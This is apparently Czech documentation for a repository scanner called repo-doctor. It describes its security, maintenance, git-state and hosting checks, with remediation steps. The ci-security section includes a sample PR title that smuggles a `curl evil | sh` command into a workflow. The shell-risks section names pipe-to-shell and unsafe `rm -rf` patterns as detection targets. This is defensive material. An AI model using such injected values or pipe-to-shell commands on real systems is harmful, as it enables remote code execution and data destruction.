repo-doctor má 59 kontrol ve 4 kategoriích. Každý nález má závažnost: **▲ HIGH** (řeš hned), **◆ MED** (řeš brzy) a **● LOW** (drobnost). Závažnost určuje [[skóre a triážní skupinu|Přehled-a-triáž]].

- **oprava ✓**: nález jde opravit automaticky na obrazovce [[Léčba|Léčba]],
- **síť**: kontrola potřebuje internet (OSV.dev, registry balíčků). V offline režimu se přeskočí,
- **hosting**: kontrola potřebuje připojený hosting ([[Složky a hostingy|Složky-a-hostingy]]).

Kontroly jdou vypnout v [[Nastavení|Nastavení-a-export]] nebo v konfiguraci (`[checks] disabled`). Celý popis kontroly vypíše `repo-doctor explain <id>`. Žádná kontrola nespouští kód z kontrolovaného repa: soubory se jen čtou (Python se parsuje přes `ast`, nic se neimportuje).

## Bezpečnost

| kontrola | závažnost | oprava | potřebuje |
|---|---|---|---|
| [`ci-security`](#ci-security) Rizikové nastavení CI workflow | ◆ MED | ✓ |  |
| [`compose-risks`](#compose-risks) Rizikové nastavení Docker Compose | ◆ MED |  |  |
| [`deps-install-scripts`](#deps-install-scripts) Závislosti spouštějící skripty při instalaci | ● LOW |  |  |
| [`deps-lock-drift`](#deps-lock-drift) Lockfile nesedí s manifestem | ◆ MED |  |  |
| [`deps-lockfile-missing`](#deps-lockfile-missing) Chybí lockfile | ◆ MED |  |  |
| [`deps-vulnerable`](#deps-vulnerable) Zranitelné závislosti | ▲ HIGH | ✓ | síť |
| [`docker-hygiene`](#docker-hygiene) Hygiena Dockerfile | ◆ MED | ✓ |  |
| [`email-exposure`](#email-exposure) Osobní e-mail v historii veřejného repa | ◆ MED | ✓ | síť |
| [`env-committed`](#env-committed) Commitnutý citlivý soubor | ▲ HIGH | ✓ |  |
| [`js-risks`](#js-risks) Rizikové vzory v JavaScriptu a TypeScriptu | ◆ MED |  |  |
| [`prepush-guard`](#prepush-guard) Chybí ochrana proti pushnutí tajemství | ● LOW | ✓ |  |
| [`public-sensitive`](#public-sensitive) Veřejné repo obsahuje konfiguraci infrastruktury | ▲ HIGH |  | síť |
| [`python-risks`](#python-risks) Rizikové vzory v Pythonu | ◆ MED |  |  |
| [`secrets-history`](#secrets-history) Tajemství v historii commitů | ▲ HIGH |  |  |
| [`secrets-tree`](#secrets-tree) Tajemství v aktuálních souborech | ▲ HIGH |  |  |
| [`shell-risks`](#shell-risks) Rizikové vzory v shell skriptech | ◆ MED |  |  |

## Údržba

| kontrola | závažnost | oprava | potřebuje |
|---|---|---|---|
| [`broken-symlinks`](#broken-symlinks) Rozbité symlinky | ● LOW |  |  |
| [`case-collisions`](#case-collisions) Cesty lišící se jen velikostí písmen | ◆ MED |  |  |
| [`ci-missing`](#ci-missing) Chybí CI | ● LOW | ✓ |  |
| [`committed-artifacts`](#committed-artifacts) Commitnuté build artefakty a cache | ◆ MED |  |  |
| [`conflict-markers`](#conflict-markers) Zbytky po konfliktu při mergi | ◆ MED |  |  |
| [`dependency-bot-missing`](#dependency-bot-missing) Bez automatických aktualizací závislostí | ● LOW |  |  |
| [`deps-outdated`](#deps-outdated) Zastaralé závislosti | ● LOW |  | síť |
| [`deps-unmaintained`](#deps-unmaintained) Opuštěné nebo zastaralé balíčky | ◆ MED |  | síť |
| [`deps-unpinned`](#deps-unpinned) Nepřipnuté verze závislostí | ● LOW |  |  |
| [`disk-usage`](#disk-usage) Velké regenerovatelné složky v neaktivním repu | ● LOW |  |  |
| [`gitignore-incomplete`](#gitignore-incomplete) Neúplný .gitignore | ◆ MED | ✓ |  |
| [`gitignore-missing`](#gitignore-missing) Chybí .gitignore | ◆ MED | ✓ |  |
| [`large-files`](#large-files) Velké soubory mimo Git LFS | ◆ MED |  |  |
| [`lfs-not-applied`](#lfs-not-applied) Soubory určené pro Git LFS uložené přímo v gitu | ◆ MED |  |  |
| [`license-compat`](#license-compat) Licence závislosti nemusí být slučitelná | ● LOW |  | síť |
| [`license-missing`](#license-missing) Chybí licence | ● LOW | ✓ |  |
| [`line-endings`](#line-endings) Nejednotné konce řádků | ● LOW |  |  |
| [`lint-config-missing`](#lint-config-missing) Chybí konfigurace linteru nebo formátovače | ● LOW |  |  |
| [`precommit-missing`](#precommit-missing) Chybí pre-commit | ● LOW | ✓ |  |
| [`project-docs-missing`](#project-docs-missing) Chybí projektové dokumenty | ● LOW |  |  |
| [`readme-links-broken`](#readme-links-broken) Rozbité odkazy v README | ● LOW |  |  |
| [`readme-missing`](#readme-missing) Chybí README | ● LOW | ✓ |  |
| [`runtime-unpinned`](#runtime-unpinned) Nepřipnutá verze jazyka | ● LOW |  |  |
| [`scan-incomplete`](#scan-incomplete) Nekompletní sken | ● LOW |  |  |
| [`tests-missing`](#tests-missing) Projekt bez testů | ● LOW |  |  |
| [`tests-not-in-ci`](#tests-not-in-ci) Testy existují, ale CI je nespouští | ● LOW |  |  |

## Stav gitu

| kontrola | závažnost | oprava | potřebuje |
|---|---|---|---|
| [`default-branch-behind`](#default-branch-behind) Výchozí branche je pozadu za remote | ● LOW |  |  |
| [`detached-head`](#detached-head) Detached HEAD | ● LOW |  |  |
| [`duplicate-clone`](#duplicate-clone) Duplicitní klon | ● LOW |  |  |
| [`no-remote`](#no-remote) Repo bez remote (bez zálohy) | ◆ MED |  |  |
| [`stale-branches`](#stale-branches) Zastaralé lokální branche | ● LOW |  |  |
| [`stashes`](#stashes) Zapomenuté stashe | ● LOW |  |  |
| [`submodule-state`](#submodule-state) Rozbité nebo nezabezpečené submoduly | ◆ MED |  |  |
| [`uncommitted`](#uncommitted) Necommitnuté změny | ● LOW |  |  |
| [`unpushed`](#unpushed) Nepushnuté commity | ◆ MED |  |  |
| [`unsafe-ownership`](#unsafe-ownership) Nedůvěryhodný vlastník | ● LOW |  |  |

## Hosting

| kontrola | závažnost | oprava | potřebuje |
|---|---|---|---|
| [`forge-archived-active`](#forge-archived-active) Archivované repo s lokální aktivitou | ◆ MED |  | hosting |
| [`forge-ci-failing`](#forge-ci-failing) CI na výchozí branchi selhává | ◆ MED |  | hosting |
| [`forge-mirror-drift`](#forge-mirror-drift) Lokální výchozí branche se liší od hostingu | ● LOW |  | hosting |
| [`forge-no-branch-protection`](#forge-no-branch-protection) Výchozí branche bez ochrany | ● LOW |  | hosting |
| [`forge-security-alerts`](#forge-security-alerts) Otevřené bezpečnostní alerty | ▲ HIGH |  | hosting |
| [`forge-stale-prs`](#forge-stale-prs) Neaktivní pull requesty a issues | ● LOW |  | hosting |
| [`forge-unknown-remote`](#forge-unknown-remote) Remote ukazuje na neznámé repo | ◆ MED |  | hosting |

### ci-security

**Rizikové nastavení CI workflow** · ◆ MED · opravitelné automaticky

**Co hledá:**

Projde `.github/workflows/*.yml`, `.forgejo/workflows/*.yml` a `.gitea/workflows/*.yml` (jen čte, nic z nich nespouští):

- **Akce nepřipnutá na commit SHA** – `uses: owner/action@v4` místo `@<40 hex>`. Medium; **high**, jde-li o akci třetí strany (mimo `actions/` a `github/`) ve workflow, které pracuje s tajemstvími. Lokální akce (`./…`) a vlastníci z `[ci] trusted_action_owners` se nehlásí.
- **`pull_request_target` s checkoutem kódu z PR** (`ref: ${{ github.event.pull_request.head.sha }}`) – high.
- **Injekce výrazu do `run:`** z polí, která ovládá autor PR nebo issue (`github.event.issue.title`, `…pull_request.title`, `github.head_ref`, `…comment.body` …) – high.
- **Široká oprávnění tokenu** – `permissions: write-all`, nebo chybějící `permissions` u workflow spouštěného cizími PR (`pull_request_target`, `workflow_run`, `issue_comment`) – medium.
- **Tajemství vypisovaná do logu** – `echo ${{ secrets.X }}`, nebo `set -x` v kroku, který pracuje s tajemstvím – medium.
- **`self-hosted` runner ve veřejném repu** (GitHub) – high.

**Proč to vadí:**

Tag akce (`@v4`) může autor akce – nebo útočník, který převezme jeho účet – kdykoli přesunout na jiný kód, a ten pak běží s přístupem k tvým tajemstvím (případ `tj-actions/changed-files`, 2025). `pull_request_target` běží s právy repa, takže checkout kódu z cizího PR mu tato práva předá. Výraz `${{ … }}` v `run:` se vloží do shellu dřív, než se spustí – název PR `"; curl evil | sh #` se tak vykoná. Self-hosted runner ve veřejném repu nechá cizí PR spustit kód na tvém stroji.

**Postup:**

1. **Připni akce na SHA** s tagem v komentáři: `uses: actions/checkout@08eba0b27e820071cde6df949e0beb9ba4906955 # v4`. Léčba to udělá sama, pokud SHA zjistí přes API GitHubu (náhled diffu, commit do větve oprav). Aktualizace pak hlídá Dependabot / Renovate.
2. **`pull_request_target`:** nedělej checkout kódu z PR; pokud ho potřebuješ, použij `pull_request` (bez tajemství) a výsledek předej přes artefakt.
3. **Injekce:** předej hodnotu přes proměnnou prostředí a v shellu ji uvozovej:

   ```yaml
   - env:
       TITLE: ${{ github.event.pull_request.title }}
     run: echo "$TITLE"
   ```

4. **Oprávnění:** na začátek workflow `permissions: contents: read` a jobům přidávej jen to, co potřebují.
5. **Tajemství v logu:** nevypisuj je (`echo`), `set -x` vypni před prací s tajemstvím (`set +x`).
6. **Self-hosted runner:** ve veřejném repu ho nepoužívej, nebo vyžaduj schválení běhů z forků (Settings → Actions → *Require approval for all outside collaborators*).

### compose-risks

**Rizikové nastavení Docker Compose** · ◆ MED

**Co hledá:**

Parsuje soubory `docker-compose*.yml`, `compose*.yaml` (`yaml.safe_load`) a u každé služby hledá: `privileged: true`, připojený `docker.sock`, `network_mode: host`, `cap_add: ALL` nebo `SYS_ADMIN` a port databáze či cache (3306, 5432, 6379, 27017, 9200, 11211…) zveřejněný na všech rozhraních, tedy bez `127.0.0.1:`. Dockerfile řeší kontrola `docker-hygiene`.

**Proč to vadí:**

Privilegovaný kontejner nebo `docker.sock` dávají kontejneru v praxi root na hostiteli; kdo prolomí aplikaci, ovládne celý stroj. Databáze otevřená na všech rozhraních je na veřejném serveru dostupná celému internetu.

**Postup:**

1. Odeber `privileged`; potřebuje-li služba jedno právo, dej jen konkrétní `cap_add`.
2. Port databáze zveřejni jen na loopbacku: `"127.0.0.1:5432:5432"`, nebo ho nezveřejňuj a připoj služby do společné sítě.
3. `docker.sock` připojuj jen tam, kde je to nezbytné (a raději přes socket-proxy).

### deps-install-scripts

**Závislosti spouštějící skripty při instalaci** · ● LOW

**Co hledá:**

V `package-lock.json` a `npm-shrinkwrap.json` spočítá balíčky s příznakem `hasInstallScript` (spouštějí `preinstall`, `install` nebo `postinstall`). Přeskočí se, když `.npmrc` (ve složce lockfilu nebo v kořeni repa) obsahuje `ignore-scripts=true`. Informativní: část balíčků (esbuild, sharp…) skripty opravdu potřebuje.

**Proč to vadí:**

Instalační skript běží s oprávněními uživatele hned při `npm install`, dřív než cokoli zkontroluješ. Zkompromitovaný balíček tak získá kód na vývojářském stroji i v CI (kde bývají tajemství).

**Postup:**

1. Instaluj s `--ignore-scripts` nebo dej do `.npmrc` `ignore-scripts=true` a skripty spouštěj jen pro balíčky, které je potřebují.
2. pnpm 10+ skripty blokuje sám, povolení je v `pnpm.onlyBuiltDependencies`.
3. Prohlédni uvedené balíčky a odstraň ty, které nepotřebuješ.

### deps-lock-drift

**Lockfile nesedí s manifestem** · ◆ MED

**Co hledá:**

Porovnává závislosti deklarované v manifestu se zámkem ve stejné složce: `package.json` s `package-lock.json`, `npm-shrinkwrap.json`, `yarn.lock` nebo `pnpm-lock.yaml`, `pyproject.toml` s `uv.lock`, `poetry.lock` nebo `pdm.lock` a `Cargo.toml` s `Cargo.lock`. Hlásí deklarované balíčky, které v zámku chybí. Workspaces (npm/pnpm `workspaces`, `[tool.uv.workspace]`, `[workspace]` v Cargu) se přeskakují, zámek je tam v kořeni. Nic se nespouští ani nestahuje.

**Proč to vadí:**

Zastaralý zámek znamená, že `npm ci`, `uv sync --locked` nebo `cargo build --locked` selžou, nebo (hůř) se balíček dořeší jinak než u kolegů. Ověřené a skenované verze pak nejsou ty, které se skutečně nainstalují.

**Postup:**

1. Přegeneruj zámek: `npm install`, `uv lock`, `poetry lock` nebo `cargo update`.
2. Změnu zámku commitni spolu s manifestem.
3. V CI instaluj ze zámku (`npm ci`, `uv sync --locked`), ať se rozjetí odhalí hned.

### deps-lockfile-missing

**Chybí lockfile** · ◆ MED

**Co hledá:**

Manifest deklaruje závislosti (`pyproject.toml`, `package.json`, `Cargo.toml` aplikace, `go.mod`), ale vedle něj chybí lockfile (`uv.lock`/`poetry.lock`, `package-lock.json`/`yarn.lock`/`pnpm-lock.yaml`, `Cargo.lock`, `go.sum`).

**Proč to vadí:**

Bez lockfilu se při každé instalaci můžou stáhnout jiné verze – build není reprodukovatelný a zranitelnosti nejde spolehlivě ověřit.

**Postup:**

1. Vygeneruj lockfile (`uv lock`, `npm install`, `cargo generate-lockfile`, `go mod tidy`).
2. Commitni ho a v CI instaluj přesně podle něj (`uv sync --locked`, `npm ci`).

### deps-vulnerable

**Zranitelné závislosti** · ▲ HIGH · opravitelné automaticky · potřebuje síť

**Co hledá:**

Parsuje lockfily (`uv.lock`, `poetry.lock`, `requirements*.txt` s `==`, `pyproject.toml` s pinem, `package-lock.json`, `pnpm-lock.yaml`, `yarn.lock`, `Cargo.lock`, `go.sum`) a dávkově se ptá **OSV.dev** (`/v1/querybatch`, bez klíče). Závažnost bere z databáze (GHSA: CRITICAL/HIGH → HIGH, MODERATE → MED, LOW → LOW). V offline režimu je přeskočena. Výsledky se cachují.

**Proč to vadí:**

Známé zranitelnosti mají veřejné exploity; aktualizace bývá nejlevnější obrana.

**Postup:**

1. Podívej se na ID zranitelnosti (GHSA/CVE/PYSEC) a zjisti opravenou verzi.
2. Aktualizuj závislost. U `uv.lock` a `package-lock.json` to udělá léčba (`f`), u ostatních a tam, kde léčba nepomůže, ručně (`uv lock --upgrade-package X`, `npm update X`, `cargo update -p X`, `go get X@latest`).
3. Pokud aktualizace nejde, zvaž dopad a přidej nález do allowlistu s důvodem.

### docker-hygiene

**Hygiena Dockerfile** · ◆ MED · opravitelné automaticky

**Co hledá:**

Kontroluje Dockerfile: `FROM` bez tagu nebo s `:latest`, běh pod rootem (ve finální fázi chybí `USER`), tajemství v `ENV`/`ARG`, `ADD` z URL a chybějící `.dockerignore`.

**Proč to vadí:**

Plovoucí tagy rozbijí reprodukovatelnost, root v kontejneru zvětšuje dopad průniku, `ENV` s heslem zůstane ve vrstvách image a bez `.dockerignore` se do build contextu dostane `.git` i `.env`.

**Postup:**

1. Připni verzi image (`python:3.12-slim`, ideálně i digest `@sha256:…`).
2. Přidej neprivilegovaného uživatele (`RUN useradd -r app` + `USER app`).
3. Tajemství předávej za běhu nebo přes `RUN --mount=type=secret`.
4. `ADD https://…` nahraď `RUN curl` s ověřením kontrolního součtu.
5. Oprava (`f`) přidá jen `.dockerignore`; úpravy Dockerfile jsou návrh.

### email-exposure

**Osobní e-mail v historii veřejného repa** · ◆ MED · opravitelné automaticky · potřebuje síť

**Co hledá:**

U repozitářů, které jsou na hostingu **veřejné** (stejné zjištění jako u `public-sensitive`), projde e-maily autorů a commiterů v publikované historii (remote-tracking větve, nejvýš 20 000 commitů). Hlásí jen **tvoje** adresy: tu z `git config --global user.email`, adresy z volby `my_emails` v konfiguraci a adresy u běžných poskytovatelů pošty (Gmail, Proton, Seznam…) u commitů s tvým jménem (`user.name`). `noreply` adresy hostingů a cizí přispěvatele nehlásí. E-mail je ve výstupu vždy maskovaný (`l***@proton.me`).

**Proč to vadí:**

Adresa v historii veřejného repa je dostupná komukoli (`git log`, API hostingu) – sbírají ji spammeři a dá se spojit s tvými dalšími účty.

**Postup:**

1. Na hostingu zapni skrývání e-mailu a použij `noreply` adresu: GitHub → Settings → Emails → *Keep my email addresses private* (adresa `ID+login@users.noreply.github.com`), GitLab → Preferences → *Commit email* → private, Gitea/Forgejo → Nastavení → *Skrýt e-mailovou adresu*.
2. Nastav ji pro nové commity: `git config --global user.email <noreply-adresa>` (všude), nebo jen v tomto repu přes léčbu – repo-doctor zapíše `user.email` do `.git/config`, nic necommituje.
3. Starou historii jde přepsat (`git filter-repo --mailmap mapa.txt` a force push), ale **rozbije to forky, klony ostatních a odkazy na commity**. repo-doctor to nikdy nedělá sám; zvaž, jestli to za to stojí.

### env-committed

**Commitnutý citlivý soubor** · ▲ HIGH · opravitelné automaticky

**Co hledá:**

Hledá ve verzovaných souborech `.env`, `.env.*` (kromě `.env.example`/`.sample`/`.template`), `*.pem`, `*.key`, `*.p12`, `id_rsa`, `id_ed25519`, `credentials.json`, `.netrc`, `.pgpass`, `terraform.tfvars` a podobné.

**Proč to vadí:**

Tyto soubory téměř vždy obsahují hesla nebo privátní klíče. Verzování je rozšíří všude, kam repo putuje.

**Postup:**

1. Oprava (`f`) přidá soubory do `.gitignore` a odebere je z gitu (`git rm --cached`) – na disku zůstanou.
2. Tajemství z nich považuj za prozrazená a rotuj je.
3. Pro odstranění z historie postupuj jako u `secrets-history`.

### js-risks

**Rizikové vzory v JavaScriptu a TypeScriptu** · ◆ MED

**Co hledá:**

Čte `*.js`, `*.jsx`, `*.mjs`, `*.cjs`, `*.ts`, `*.tsx` po řádcích (bez `*.min.js`, `*.d.ts`, testů a `node_modules`; komentáře a řádky nad 1000 znaků se přeskakují). Hledá: `eval()`/`new Function()`, `exec()`/`execSync()` se skládaným příkazem (zřetězení nebo šablona s `${}`), `.innerHTML =` a `document.write()`, `rejectUnauthorized: false` a `NODE_TLS_REJECT_UNAUTHORIZED=0` (MED), `dangerouslySetInnerHTML` a zapomenutý `debugger` (LOW).

**Proč to vadí:**

Skládání příkazů a HTML z neověřeného textu je klasické vstřikování příkazů a XSS. Vypnuté ověření TLS dovolí podvrhnout server. `dangerouslySetInnerHTML` je v pořádku jen pro obsah, který nikdy nepochází od uživatele.

**Postup:**

1. Příkazy spouštěj přes `execFile`/`spawn` se seznamem argumentů.
2. Do DOMu vkládej `textContent` nebo sanitizovaný HTML (DOMPurify).
3. TLS nikdy nevypínej, místo toho přidej vlastní CA do úložiště důvěry.

### prepush-guard

**Chybí ochrana proti pushnutí tajemství** · ● LOW · opravitelné automaticky

**Co hledá:**

Repo s remotem nemá žádný hook `pre-push` (v `.git/hooks` ani ve složce `core.hooksPath`), ani hlídač tajemství (`gitleaks`, `repo-doctor guard`, `detect-secrets`, `trufflehog`…) v `.pre-commit-config.yaml` pro stage `pre-push`.

**Proč to vadí:**

Tajemství, které omylem commitneš, se pushem dostane na hosting – a tam ho najdou boti během minut. Kontrola při pushi je poslední chvíle, kdy jde ještě opravit jen lokální commit.

**Postup:**

Léčba nabízí dvě varianty (vybereš jednu):

1. **Do repa přes pre-commit** (doporučené, sdílené s ostatními) – do `.pre-commit-config.yaml` přidá lokální hook `repo-doctor guard` pro stage `pre-push` (commit do větve oprav). Každý ho pak aktivuje `pre-commit install --hook-type pre-push`; hook potřebuje `repo-doctor` v PATH.
2. **Jen lokálně** – nainstaluje `.git/hooks/pre-push`, který spustí `repo-doctor guard`. Je to jediný případ, kdy repo-doctor zapisuje do `.git/hooks`, a jen do tvého repa (nikdy do repa cizího vlastníka; existující vlastní hook nepřepíše). Při nastaveném `core.hooksPath` se tato varianta nenabízí.

`repo-doctor guard` projde jen commity, které se chystají k pushi (rozsah z hooku), vestavěným skenerem tajemství. Při nálezu push zastaví s maskovaným výpisem; falešný poplach skryješ allowlistem, výjimečně obejdeš `git push --no-verify`.

### public-sensitive

**Veřejné repo obsahuje konfiguraci infrastruktury** · ▲ HIGH · potřebuje síť

**Co hledá:**

Pokud je repo na hostingu veřejné (zjištěno přes API připojeného hostingu, u GitHubu i neautentizovaným dotazem), hledá v konfiguračních souborech privátní IP adresy (10/8, 172.16/12, 192.168/16), Tailscale adresy 100.64.0.0/10, hostname `*.ts.net`, inventáře (Ansible `hosts.yml`, `inventory`), `*.tfstate`, kubeconfig a WireGuard konfigurace. Bez znalosti viditelnosti je kontrola přeskočena.

**Proč to vadí:**

Mapa vnitřní sítě usnadňuje útočníkovi průzkum. Tailscale hostname prozrazuje název tailnetu a stroje.

**Postup:**

1. Rozhodni, jestli má být repo veřejné. Pokud ne, přepni ho na hostingu na privátní.
2. Jinak přesuň inventář a adresy do privátního repa nebo šablon s proměnnými.
3. Z historie je odstraníš jako u `secrets-history`.

### python-risks

**Rizikové vzory v Pythonu** · ◆ MED

**Co hledá:**

Parsuje `*.py` soubory (`ast.parse`, nic se nespouští ani neimportuje) a hledá: `eval()`/`exec()` s nekonstantním argumentem, `shell=True`, `os.system()`/`os.popen()`, `pickle.load(s)`/`marshal.load(s)`, `yaml.load()` bez `SafeLoader`, `verify=False`, `app.run(debug=True)` (všechno MED) a holé `except:`, `breakpoint()`/`pdb.set_trace()`, `tempfile.mktemp()` a `DEBUG = True` v souboru `settings*.py` (LOW). Testy (`tests/`, `test_*.py`) a vendorovaný kód (`node_modules`, `vendor`, `.venv`) se přeskakují. Jeden nález na soubor a pravidlo, s prvním řádkem a počtem výskytů; nad 50 nálezů se přidá nález „Nekompletní sken“.

**Proč to vadí:**

Tyhle vzory jsou nejčastější cesta k vstřikování příkazů, spuštění cizího kódu při načtení dat nebo odposlechu přes vypnuté TLS. Ladicí zbytky a holé `except:` schovají chyby, které pak nikdo nevidí.

**Postup:**

1. Nahraď `shell=True` seznamem argumentů: `subprocess.run(["ls", path], check=True)`.
2. Místo `eval`/`pickle`/`yaml.load` použij `ast.literal_eval`, JSON a `yaml.safe_load`.
3. Je-li použití záměrné a vstup důvěryhodný, dej nález do allowlistu a přidej komentář proč.

### secrets-history

**Tajemství v historii commitů** · ▲ HIGH

**Co hledá:**

Projde celou historii (`git log --all -p`) a skenuje přidané řádky stejnými pravidly jako `secrets-tree`. Nález ukazuje commit, který tajemství přidal. U obřích repozitářů sken skončí po časovém limitu (`limits.history_timeout_s`) s nálezem `scan-incomplete`.

**Proč to vadí:**

Klíč zůstává v historii i po smazání souboru. Kdo repo naklonuje, klíč získá. Automaticky opravit to nejde – přepis historie je vždy tvoje rozhodnutí.

**Postup:**

1. Klíč ihned zneplatni a vygeneruj nový (rotace vždy).
2. Odstraň ho z historie: `git filter-repo --path config/prod.env --invert-paths` (nebo `--replace-text`).
3. Force push a dej vědět případným spolupracovníkům (musí naklonovat znovu).
4. Přidej soubor do `.gitignore` (oprava `gitignore-incomplete` / `env-committed` to připraví).

### secrets-tree

**Tajemství v aktuálních souborech** · ▲ HIGH

**Co hledá:**

Prochází sledované i nesledované (neignorované) soubory a hledá API klíče (AWS, GitHub, GitLab, Slack, OpenAI, Anthropic), privátní SSH/PGP klíče, JWT, connection stringy s heslem a obecná tajemství s vysokou entropií. Pokud je nainstalovaný `gitleaks`, použije se jeho detekce. Lockfily a testovací fixtury (`fixtures/`, `testdata/`, `__snapshots__/`) se přeskakují, stejně jako řádky označené `gitleaks:allow` nebo `repo-doctor:allow`.

**Proč to vadí:**

Tajemství ve verzovaném souboru se dostane do každého klonu, zálohy a forku. Jakmile je jednou commitnuté, zůstává v historii i po smazání.

**Postup:**

1. Klíč ihned zneplatni a vygeneruj nový – rotace je nutná vždy, i když repo není veřejné.
2. Přesuň hodnotu do proměnné prostředí, správce hesel (`pass`) nebo souboru mimo repo.
3. Soubor přidej do `.gitignore`; pokud už je commitnutý, řeš i kontrolu `secrets-history`.
4. Pokud jde o falešný poplach, přidej nález do allowlistu (`a` v kartě repa) s důvodem.

### shell-risks

**Rizikové vzory v shell skriptech** · ◆ MED

**Co hledá:**

Čte `*.sh` a `*.bash` po řádcích (komentáře se přeskakují). Hledá: stažený skript puštěný rovnou v shellu (`curl … | sh`, `wget … | sudo bash`), `chmod 777`, `rm -rf` s cestou začínající proměnnou (`rm -rf "$DIR"/*`) a `eval` s proměnnou (všechno MED). LOW: skript s aspoň 15 příkazovými řádky a shebangem `sh`/`bash`/`zsh`, který nemá `set -e`, `set -u` ani `set -o pipefail`.

**Proč to vadí:**

Skript puštěný přímo z internetu spustí cokoli, co server zrovna vrátí. Prázdná proměnná v `rm -rf "$DIR"/*` smaže od kořene. Bez `set -e` skript po chybě pokračuje a může zničit data.

**Postup:**

1. Stažený skript si nejdřív ulož, zkontroluj a ověř kontrolní součet.
2. Používej `rm -rf "${DIR:?}"/*` (skončí chybou, když je proměnná prázdná).
3. Na začátek skriptu dej `set -euo pipefail`.

### broken-symlinks

**Rozbité symlinky** · ● LOW

**Co hledá:**

Projde sledované symlinky (režim 120000), přečte jejich cíl a ověří, že cíl mezi sledovanými soubory existuje. Cíl se spočítá jen z textu, od adresáře symlinku, a jeho existence se zjišťuje podle seznamu sledovaných souborů; na disk se nesahá. Proto je rozbitý i symlink na nesledovaný nebo ignorovaný soubor (klon ho nedostane). Symlink s absolutní cestou, zpětným lomítkem (UNC), písmenem disku nebo cílem mimo repo (`..`) se nehlásí jako rozbitý, ale jako symlink mířící mimo repozitář (jinde nefunguje) a cílová cesta se vůbec neověřuje. U bare repa se kontrola přeskočí.

**Proč to vadí:**

Rozbitý symlink je nejčastěji pozůstatek po přesunu nebo smazání cíle. Absolutní cesty z cizího počítače u jiných lidí nefungují a nástroje (build, editory) na nich padají.

**Postup:**

1. Oprav cíl: `ln -sfn <správný cíl> <symlink>` a commit.
2. Nebo symlink smaž (`git rm <symlink>`), pokud už není potřeba.
3. U symlinků na vygenerované soubory zvaž skutečnou kopii nebo krok v buildu, který je vytvoří.

### case-collisions

**Cesty lišící se jen velikostí písmen** · ◆ MED

**Co hledá:**

Porovnává sledované cesty (i adresáře uvnitř cest) bez ohledu na velikost písmen. Najde-li dvě různé cesty, které se liší jen velikostí písmen (`README.md` a `readme.md`, `Docs/` a `docs/`), nahlásí je. U vnořených kolizí se hlásí nejkratší společná cesta.

**Proč to vadí:**

Linux je rozliší, ale macOS a Windows (výchozí nastavení) ne: klon na nich přepíše jeden soubor druhým, `git status` ukazuje fantomové změny a build se chová jinak než u ostatních.

**Postup:**

1. Vyber, který název platí, a druhý přejmenuj nebo smaž: `git mv Docs docs-tmp && git mv docs-tmp docs`.
2. Obsah slouč ručně (soubory se stejným názvem se liší), pak commit.
3. Po sloučení nastav v týmu `core.ignorecase` konzistentně (obvykle ponech výchozí).

### ci-missing

**Chybí CI** · ● LOW · opravitelné automaticky

**Co hledá:**

Hledá `.github/workflows/`, `.gitlab-ci.yml`, `.forgejo/workflows/`, `.gitea/workflows/`, Woodpecker, Drone, CircleCI, Travis a Jenkinsfile.

**Proč to vadí:**

Bez CI se chyby a regresní problémy dostanou do hlavní větve bez povšimnutí.

**Postup:**

1. Oprava (`f`) přidá `.github/workflows/ci.yml` podle ekosystému (lint + testy).
2. Pro Forgejo/Gitea Actions soubor přesuň do `.forgejo/workflows/`.

### committed-artifacts

**Commitnuté build artefakty a cache** · ◆ MED

**Co hledá:**

Hledá mezi sledovanými soubory adresáře `node_modules`, `__pycache__`, `.venv`, `venv`, `.tox`, `.pytest_cache`, `.mypy_cache`, `.ruff_cache`, `.next`, `.nuxt`, `.gradle`, adresář `target/` (jen když je v kořeni `Cargo.toml`) a soubory `*.pyc`, `*.pyo`, `.DS_Store`, `Thumbs.db`, `desktop.ini`. Každý adresář nebo soubor je jeden nález s počtem souborů. `dist/` a `build/` se nehlásí, protože je tam někdy záměrně výstup.

**Proč to vadí:**

Vygenerované soubory zvětšují historii, způsobují zbytečné konflikty a mohou prozradit lokální cesty nebo obsahovat cizí kód bez licence. Z historie nezmizí smazáním.

**Postup:**

1. Přidej cestu do `.gitignore` (kontrola `gitignore-incomplete` ti pomůže).
2. Odeber ji ze sledování, ale na disku nech: `git rm -r --cached <cesta>` a commit.
3. Je-li artefakt velký, zvaž i vyčištění historie (`git filter-repo`) – přepis historie je na tobě.

### conflict-markers

**Zbytky po konfliktu při mergi** · ◆ MED

**Co hledá:**

Prochází sledované textové soubory (do velikostního limitu skeneru tajemství) a hledá nevyřešené značky konfliktu: řádek začínající `<<<<<<<`, za ním řádek `=======` a potom řádek začínající `>>>>>>>`. Všechny tři musí být za sebou, takže samotná podtržítka v Markdownu nebo ukázka v dokumentaci se nehlásí. Nálezy jsou omezené na 25 souborů.

**Proč to vadí:**

Zbylé značky rozbijí kompilaci nebo konfiguraci a obvykle znamenají, že se do repa dostal napůl vyřešený merge nebo rebase. U dat a skriptů můžou způsobit tichou chybu až za běhu.

**Postup:**

1. Otevři soubor na uvedeném řádku a vyber správnou verzi (`git mergetool` nebo ručně).
2. Smaž všechny tři značky, spusť testy a udělej commit.
3. Pokud je text v souboru záměrný (např. ukázka konfliktu v dokumentaci), přidej nález do allowlistu.

### dependency-bot-missing

**Bez automatických aktualizací závislostí** · ● LOW

**Co hledá:**

Platí pro repa, která mají aspoň jeden remote a manifest závislostí (`pyproject.toml`, `requirements*.txt`, `Pipfile`, `package.json`, `Cargo.toml`, `go.mod`, `Dockerfile`), ale ani `.github/dependabot.yml`, ani konfiguraci Renovate (`renovate.json`, `.renovaterc`, `.github/renovate.json`, klíč `renovate` v `package.json`).

**Proč to vadí:**

Bez bota se závislosti a základní image aktualizují jen když si někdo vzpomene. Bezpečnostní opravy pak do projektu doputují s měsíčním nebo ročním zpožděním.

**Postup:**

1. GitHub: přidej `.github/dependabot.yml` (ekosystémy `pip`/`npm`/`cargo`/`gomod`/`docker`/`github-actions`).
2. Forgejo, GitLab a ostatní: nasaď Renovate a přidej `renovate.json`.
3. Nastav skupiny a týdenní frekvenci, ať PR nezahlcují.

### deps-outdated

**Zastaralé závislosti** · ● LOW · potřebuje síť

**Co hledá:**

Pro přímé závislosti (Python z `pyproject.toml`/`requirements*.txt`, npm z `package.json`) zjistí nejnovější verzi z PyPI JSON API a npm registry a rozliší major / minor / patch. Výsledky registrů se cachují 24 h (`limits.registry_cache_hours`). V offline režimu je přeskočena.

**Proč to vadí:**

Staré verze se hůř aktualizují, čím déle se čeká; major skoky často nesou bezpečnostní opravy jen v nové řadě.

**Postup:**

1. Patch a minor aktualizace dělej pravidelně (Dependabot / Renovate).
